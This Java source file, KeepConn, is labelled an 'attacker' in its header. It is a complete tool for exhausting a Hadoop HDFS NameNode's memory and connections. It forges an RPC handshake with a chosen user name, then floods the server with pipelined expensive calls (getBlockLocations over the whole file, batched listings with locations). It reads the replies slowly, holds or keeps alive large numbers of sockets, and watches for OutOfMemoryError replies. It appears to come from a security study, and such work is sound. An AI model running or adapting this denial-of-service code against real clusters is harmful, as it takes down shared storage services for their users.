import java.io.*;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.security.SecureRandom;
import java.util.*;
import java.util.concurrent.*;
import java.util.concurrent.atomic.*;
import org.apache.hadoop.thirdparty.protobuf.ByteString;
import org.apache.hadoop.thirdparty.protobuf.CodedInputStream;
import org.apache.hadoop.thirdparty.protobuf.Message;
import org.apache.hadoop.ipc.protobuf.RpcHeaderProtos.*;
import org.apache.hadoop.ipc.protobuf.IpcConnectionContextProtos.*;
import org.apache.hadoop.ipc.protobuf.ProtobufRpcEngine2Protos.RequestHeaderProto;
import org.apache.hadoop.hdfs.protocol.proto.ClientNamenodeProtocolProtos.*;
import org.apache.hadoop.hdfs.protocol.proto.HdfsProtos.*;

/**
 * U31 attacker (design §2.5). Plain java.net.Socket, no Hadoop Client; frames as S1 A4's HolderClient (hrpc 9,0,0,
 * context frame effectiveUser=<user>, protocol ClientProtocol). P workers, each looping:
 *   open (TCP_NODELAY) -> handshake -> send <calls> identical call frames back to back (call ids 0..calls-1)
 *   slow: read exactly the first 4 bytes (length prefix of the first response) unbuffered, pause <pause-ms>, then read
 *         every response in full into a fixed 1 MiB buffer (header parsed: status, call id; frame length checked)
 *   fast: read every response at once through a 1 MiB BufferedInputStream
 *   then keep the socket open and silent (default) or close it (--close-after 1).
 * Calls: --method gbl  getBlockLocations{src=<path>, offset 0, length Long.MAX_VALUE}
 *        --method batch getBatchedListing{paths = <path> x m, needLocation = true}   (arm TB)
 * Until <conns> connections are opened (tickets), then workers idle until the cap is raised or "close".
 * Control files in --cmd-dir (polled every 200 ms):
 *   stop       stop opening new connections (endpoint seen by the driver)
 *   close      close every socket and exit
 *   cap        new connection cap (one integer; extension E)
 *   keepalive  start the keep-alive thread: getFileInfo("/") on every kept connection every 10 s, read at once (E)
 * Written by the attacker into --cmd-dir: paused-<n> (a histogram pause began before ticket n), capdone-<cap> (every
 * ticket below the cap answered or failed), oom (a response carried java.lang.OutOfMemoryError).
 * Log (stdout): one JSON line per connection; a summary line every 100 connections and at the end.
 * --decode 1: parse the first response body (GetBlockLocationsResponseProto: blocks, last block, locations per block).
 */
public class KeepConn {
  static final String proto = "org.apache.hadoop.hdfs.protocol.ClientProtocol";
  static String host, user, path, mode, method; static int port, calls, m, pauseMs, par, pauseS; static boolean closeAfter, decode;
  static volatile int cap; static int[] pauseAt; static int nextPause = 0; static long pauseUntil = 0;
  static final AtomicInteger tickets = new AtomicInteger(), answered = new AtomicInteger(), errors = new AtomicInteger(),
      done = new AtomicInteger(), oomResp = new AtomicInteger(), kaCalls = new AtomicInteger(), kaErr = new AtomicInteger();
  static volatile boolean stop = false, closing = false;
  static File dir;
  static final Set<Conn> all = ConcurrentHashMap.newKeySet();
  static final ConcurrentLinkedQueue<Conn> kept = new ConcurrentLinkedQueue<>();
  static final class Conn { Socket s; OutputStream os; InputStream raw; ByteString cid; int callId; int idx; }

  static synchronized void out(String line) { System.out.println(line); System.out.flush(); }
  static void log(String ev, String kv) { out("{\"t\":" + System.currentTimeMillis() + ",\"ev\":\"" + ev + "\"" + (kv.isEmpty() ? "" : "," + kv) + "}"); }
  static String esc(Object o) { String s = String.valueOf(o).replace('"', '\'').replace('\n', ' ').replace('\\', '/'); return s.length() > 200 ? s.substring(0, 200) : s; }
  static void touch(String name) { try { new File(dir, name).createNewFile(); } catch (IOException e) { } }

  static byte[] frame(Message... msgs) throws IOException {
    ByteArrayOutputStream b = new ByteArrayOutputStream();
    for (Message x : msgs) x.writeDelimitedTo(b);
    byte[] body = b.toByteArray();
    ByteArrayOutputStream f = new ByteArrayOutputStream();
    new DataOutputStream(f).writeInt(body.length);
    f.write(body);
    return f.toByteArray();
  }
  static byte[] callFrame(Conn c, String meth, Message req) throws IOException {
    RequestHeaderProto rh = RequestHeaderProto.newBuilder().setMethodName(meth)
        .setDeclaringClassProtocolName(proto).setClientProtocolVersion(1).build();
    return frame(RpcRequestHeaderProto.newBuilder().setRpcKind(RpcKindProto.RPC_PROTOCOL_BUFFER)
        .setRpcOp(RpcRequestHeaderProto.OperationProto.RPC_FINAL_PACKET).setCallId(c.callId++).setClientId(c.cid)
        .setRetryCount(-1).build(), rh, req);
  }
  static Message request() {
    if (method.equals("batch")) {
      List<String> ps = new ArrayList<>(m); for (int i = 0; i < m; i++) ps.add(path);
      return GetBatchedListingRequestProto.newBuilder().addAllPaths(ps).setStartAfter(ByteString.EMPTY).setNeedLocation(true).build();
    }
    return GetBlockLocationsRequestProto.newBuilder().setSrc(path).setOffset(0).setLength(Long.MAX_VALUE).build();
  }
  static String methodName() { return method.equals("batch") ? "getBatchedListing" : "getBlockLocations"; }

  static Conn open(int idx) throws IOException {
    Conn c = new Conn(); c.idx = idx;
    byte[] cid = new byte[16]; new SecureRandom().nextBytes(cid); c.cid = ByteString.copyFrom(cid);
    c.s = new Socket(); c.s.setTcpNoDelay(true);
    all.add(c);
    c.s.connect(new InetSocketAddress(host, port), 30000);
    c.os = new BufferedOutputStream(c.s.getOutputStream(), 65536);
    c.raw = c.s.getInputStream();
    c.os.write(new byte[] {'h', 'r', 'p', 'c', 9, 0, 0});
    c.os.write(frame(RpcRequestHeaderProto.newBuilder().setRpcKind(RpcKindProto.RPC_PROTOCOL_BUFFER)
            .setRpcOp(RpcRequestHeaderProto.OperationProto.RPC_FINAL_PACKET).setCallId(-3).setClientId(c.cid)
            .setRetryCount(-1).build(),
        IpcConnectionContextProto.newBuilder().setProtocol(proto)
            .setUserInfo(UserInformationProto.newBuilder().setEffectiveUser(user)).build()));
    return c;
  }
  static int readInt(InputStream in) throws IOException {
    int a = in.read(), b = in.read(), c = in.read(), d = in.read();
    if ((a | b | c | d) < 0) throw new EOFException("length prefix");
    return (a << 24) | (b << 16) | (c << 8) | d;
  }
  static void readFully(InputStream in, byte[] b, int off, int len) throws IOException {
    while (len > 0) { int r = in.read(b, off, len); if (r < 0) throw new EOFException("left " + len); off += r; len -= r; }
  }
  /** reads the rest of one response frame whose 4-byte length is known; returns "len,status,callId[,exc]" as JSON pieces */
  static String readFrame(InputStream in, long len, byte[] buf, boolean dec) throws IOException {
    int first = (int) Math.min(len, 4096);
    byte[] head = new byte[first];
    readFully(in, head, 0, first);
    long left = len - first;
    ByteArrayOutputStream whole = null;
    if (dec) { whole = new ByteArrayOutputStream((int) len); whole.write(head); }
    while (left > 0) {
      int r = in.read(buf, 0, (int) Math.min(buf.length, left));
      if (r < 0) throw new EOFException("left " + left);
      if (dec) whole.write(buf, 0, r);
      left -= r;
    }
    ByteArrayInputStream bi = new ByteArrayInputStream(head);
    RpcResponseHeaderProto h = RpcResponseHeaderProto.parseDelimitedFrom(bi);
    StringBuilder sb = new StringBuilder();
    sb.append("{\"len\":").append(len + 4).append(",\"st\":\"").append(h.getStatus()).append("\",\"cid\":").append(h.getCallId());
    if (h.getStatus() != RpcResponseHeaderProto.RpcStatusProto.SUCCESS) {
      sb.append(",\"exc\":\"").append(esc(h.getExceptionClassName())).append("\",\"msg\":\"").append(esc(h.getErrorMsg())).append("\"");
      if (String.valueOf(h.getExceptionClassName()).contains("OutOfMemoryError") || String.valueOf(h.getErrorMsg()).contains("OutOfMemoryError")) {
        oomResp.incrementAndGet(); touch("oom");
      }
    } else if (dec && method.equals("gbl")) {
      ByteArrayInputStream all = new ByteArrayInputStream(whole.toByteArray());
      RpcResponseHeaderProto.parseDelimitedFrom(all);
      GetBlockLocationsResponseProto r = GetBlockLocationsResponseProto.parseDelimitedFrom(all);
      LocatedBlocksProto lb = r.getLocations();
      int minL = Integer.MAX_VALUE, maxL = 0; long sumSize = 0;
      for (LocatedBlockProto b : lb.getBlocksList()) { minL = Math.min(minL, b.getLocsCount()); maxL = Math.max(maxL, b.getLocsCount()); sumSize += b.getB().getNumBytes(); }
      sb.append(",\"decoded\":{\"fileLength\":").append(lb.getFileLength()).append(",\"blocks\":").append(lb.getBlocksCount())
        .append(",\"hasLastBlock\":").append(lb.hasLastBlock()).append(",\"isLastBlockComplete\":").append(lb.getIsLastBlockComplete())
        .append(",\"underConstruction\":").append(lb.getUnderConstruction()).append(",\"locsMin\":").append(minL).append(",\"locsMax\":").append(maxL)
        .append(",\"sumBlockBytes\":").append(sumSize).append(",\"serializedMsg\":").append(r.getSerializedSize()).append("}");
    }
    return sb.append("}").toString();
  }

  static void oneConnection(int idx, byte[] buf) {
    long t0 = System.currentTimeMillis(), tfb = 0;
    Conn c = null; StringBuilder res = new StringBuilder();
    boolean ok = false;
    try {
      c = open(idx);
      Message req = request();
      for (int i = 0; i < calls; i++) c.os.write(callFrame(c, methodName(), req));
      c.os.flush();
      InputStream in;
      long len0;
      if (mode.equals("slow")) {
        in = c.raw;
        len0 = readInt(in) & 0xffffffffL;        // unbuffered: the server has started writing
        tfb = System.currentTimeMillis();
        Thread.sleep(pauseMs);
      } else {
        in = new BufferedInputStream(c.raw, 1 << 20);
        len0 = readInt(in) & 0xffffffffL;
        tfb = System.currentTimeMillis();
      }
      res.append("[").append(readFrame(in, len0, buf, decode));
      for (int i = 1; i < calls; i++) {
        long len = readInt(in) & 0xffffffffL;
        res.append(",").append(readFrame(in, len, buf, false));
      }
      res.append("]");
      ok = res.indexOf("\"st\":\"SUCCESS\"") >= 0 && res.indexOf("\"st\":\"ERROR\"") < 0 && res.indexOf("\"st\":\"FATAL\"") < 0;
      if (closeAfter) { c.s.close(); all.remove(c); } else kept.add(c);
      int a = answered.incrementAndGet();
      out("{\"t\":" + System.currentTimeMillis() + ",\"ev\":\"conn\",\"i\":" + idx + ",\"lport\":" + c.s.getLocalPort() + ",\"open\":" + t0
          + ",\"fb\":" + tfb + ",\"end\":" + System.currentTimeMillis() + ",\"ok\":" + ok + ",\"a\":" + a + ",\"r\":" + res + "}");
    } catch (Throwable e) {
      errors.incrementAndGet();
      out("{\"t\":" + System.currentTimeMillis() + ",\"ev\":\"conn_error\",\"i\":" + idx + ",\"open\":" + t0 + ",\"fb\":" + tfb
          + ",\"partial\":\"" + esc(res) + "\",\"error\":\"" + esc(e.getClass().getName() + ": " + e.getMessage()) + "\"}");
      if (c != null) { try { c.s.close(); } catch (IOException x) { } all.remove(c); }
    }
    int d = done.incrementAndGet();
    if (d % 100 == 0) summary("progress");
  }
  static void summary(String ev) {
    log(ev, "\"tickets\":" + Math.min(tickets.get(), cap) + ",\"done\":" + done.get() + ",\"answered\":" + answered.get() + ",\"errors\":" + errors.get()
        + ",\"kept\":" + kept.size() + ",\"open_sockets\":" + all.size() + ",\"oom_responses\":" + oomResp.get() + ",\"ka_calls\":" + kaCalls.get() + ",\"ka_errors\":" + kaErr.get());
  }

  /** next ticket, or -1 when nothing may be opened now (cap, stop); handles the histogram pauses */
  static int nextTicket() throws InterruptedException {
    while (true) {
      if (stop || closing) return -2;
      long wait;
      synchronized (KeepConn.class) {
        long now = System.currentTimeMillis();
        if (now < pauseUntil) wait = pauseUntil - now;
        else {
          int t = tickets.get();
          if (t >= cap) return -1;
          if (nextPause < pauseAt.length && t == pauseAt[nextPause]) {
            nextPause++;
            pauseUntil = now + pauseS * 1000L;
            log("pause", "\"before_ticket\":" + t + ",\"s\":" + pauseS);
            touch("paused-" + t);
            continue;
          }
          return tickets.getAndIncrement();
        }
      }
      Thread.sleep(Math.min(wait, 200));
    }
  }

  public static void main(String[] a) throws Exception {
    Map<String, String> o = new HashMap<>();
    for (int i = 0; i < a.length; i++) o.put(a[i].substring(2), a[++i]);
    host = o.get("host"); port = Integer.parseInt(o.getOrDefault("port", "8020")); user = o.getOrDefault("user", "attacker");
    path = o.get("path"); mode = o.getOrDefault("mode", "slow"); method = o.getOrDefault("method", "gbl");
    calls = Integer.parseInt(o.getOrDefault("calls", "2")); m = Integer.parseInt(o.getOrDefault("m", "100"));
    pauseMs = Integer.parseInt(o.getOrDefault("pause-ms", "2000")); cap = Integer.parseInt(o.get("conns"));
    par = Integer.parseInt(o.getOrDefault("par", "32")); closeAfter = o.getOrDefault("close-after", "0").equals("1");
    decode = o.getOrDefault("decode", "0").equals("1"); pauseS = Integer.parseInt(o.getOrDefault("pause-s", "45"));
    String pa = o.getOrDefault("pause-at", "");
    pauseAt = (pa.isEmpty() || pa.equals("none")) ? new int[0] : Arrays.stream(pa.split(",")).mapToInt(Integer::parseInt).toArray();
    dir = new File(o.get("cmd-dir")); dir.mkdirs();
    log("start", "\"host\":\"" + host + "\",\"user\":\"" + user + "\",\"path\":\"" + path + "\",\"mode\":\"" + mode + "\",\"method\":\"" + method
        + "\",\"m\":" + m + ",\"calls\":" + calls + ",\"pause_ms\":" + pauseMs + ",\"conns\":" + cap + ",\"par\":" + par + ",\"close_after\":" + closeAfter
        + ",\"pause_at\":\"" + pa + "\",\"pause_s\":" + pauseS);
    ExecutorService ex = Executors.newFixedThreadPool(par);
    for (int w = 0; w < par; w++) {
      ex.submit(() -> {
        byte[] buf = new byte[1 << 20];
        try {
          while (!closing) {
            int t = nextTicket();
            if (t < 0) { Thread.sleep(200); continue; }
            oneConnection(t, buf);
          }
        } catch (InterruptedException e) { }
        return null;
      });
    }
    Thread ka = null; int capSeen = -1;
    while (true) {
      Thread.sleep(200);
      if (!stop && new File(dir, "stop").exists()) { stop = true; summary("stop"); }
      File cf = new File(dir, "cap");
      if (cf.exists()) {
        try { int nc = Integer.parseInt(new String(java.nio.file.Files.readAllBytes(cf.toPath())).trim());
              if (nc != cap) { cap = nc; log("cap", "\"conns\":" + cap); } } catch (Exception e) { }
      }
      if (ka == null && new File(dir, "keepalive").exists()) {
        ka = new Thread(KeepConn::keepAlive, "keepalive"); ka.setDaemon(true); ka.start(); log("keepalive_start", "");
      }
      if (capSeen != cap && tickets.get() >= cap && done.get() >= cap) { capSeen = cap; summary("capdone"); touch("capdone-" + cap); }
      if (new File(dir, "close").exists()) {
        closing = true; summary("close_begin");
        int n = 0;
        for (Conn c : all) { try { c.s.close(); n++; } catch (IOException e) { } }
        log("closed", "\"sockets\":" + n);
        ex.shutdownNow();
        summary("end");
        System.exit(0);
      }
    }
  }

  static void keepAlive() {
    byte[] buf = new byte[1 << 16];
    while (!closing) {
      long t0 = System.currentTimeMillis(); int n = 0;
      for (Conn c : kept) {
        if (closing) return;
        try {
          synchronized (c) {
            c.os.write(callFrame(c, "getFileInfo", GetFileInfoRequestProto.newBuilder().setSrc("/").build()));
            c.os.flush();
            long len = readInt(c.raw) & 0xffffffffL;
            readFrame(c.raw, len, buf, false);
          }
          kaCalls.incrementAndGet(); n++;
        } catch (Throwable e) { kaErr.incrementAndGet(); }
      }
      log("keepalive_pass", "\"calls\":" + n + ",\"ms\":" + (System.currentTimeMillis() - t0));
      long left = 10000 - (System.currentTimeMillis() - t0);
      if (left > 0) try { Thread.sleep(left); } catch (InterruptedException e) { return; }
    }
  }
}
